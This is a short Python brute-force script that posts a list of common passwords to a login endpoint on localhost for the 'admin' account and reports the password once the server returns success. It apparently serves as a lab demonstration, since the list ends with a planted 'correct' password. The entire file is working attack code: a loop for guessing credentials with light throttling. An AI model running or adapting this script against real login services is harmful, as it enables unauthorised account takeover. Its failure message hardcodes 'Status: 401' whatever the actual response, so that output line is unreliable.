import requests
import time

# Target configuration
URL = "http://127.0.0.1:5000/login"
USERNAME = "admin"

# DICTIONARY: Common weak passwords + the correct one at the end
PASSWORDS = ["123456", "password", "admin123", "guest", "cyber_pro_2026"]

def run_attack():
    print(f"[!] Starting Brute Force Attack on {URL}...")
    
    for pwd in PASSWORDS:
        payload = {"username": USERNAME, "password": pwd}
        
        try:
            response = requests.post(URL, json=payload)
            
            if response.status_code == 200:
                print(f"[+] CRACKED: Password is '{pwd}'")
                return # Stop if we found it
            else:
                print(f"[-] Failed attempt: {pwd} (Status: 401)")
                
        except Exception as e:
            print(f"[X] Error connecting to server: {e}")
            break
            
        # Throttling the attack slightly
        time.sleep(0.5)

if __name__ == "__main__":
    run_attack()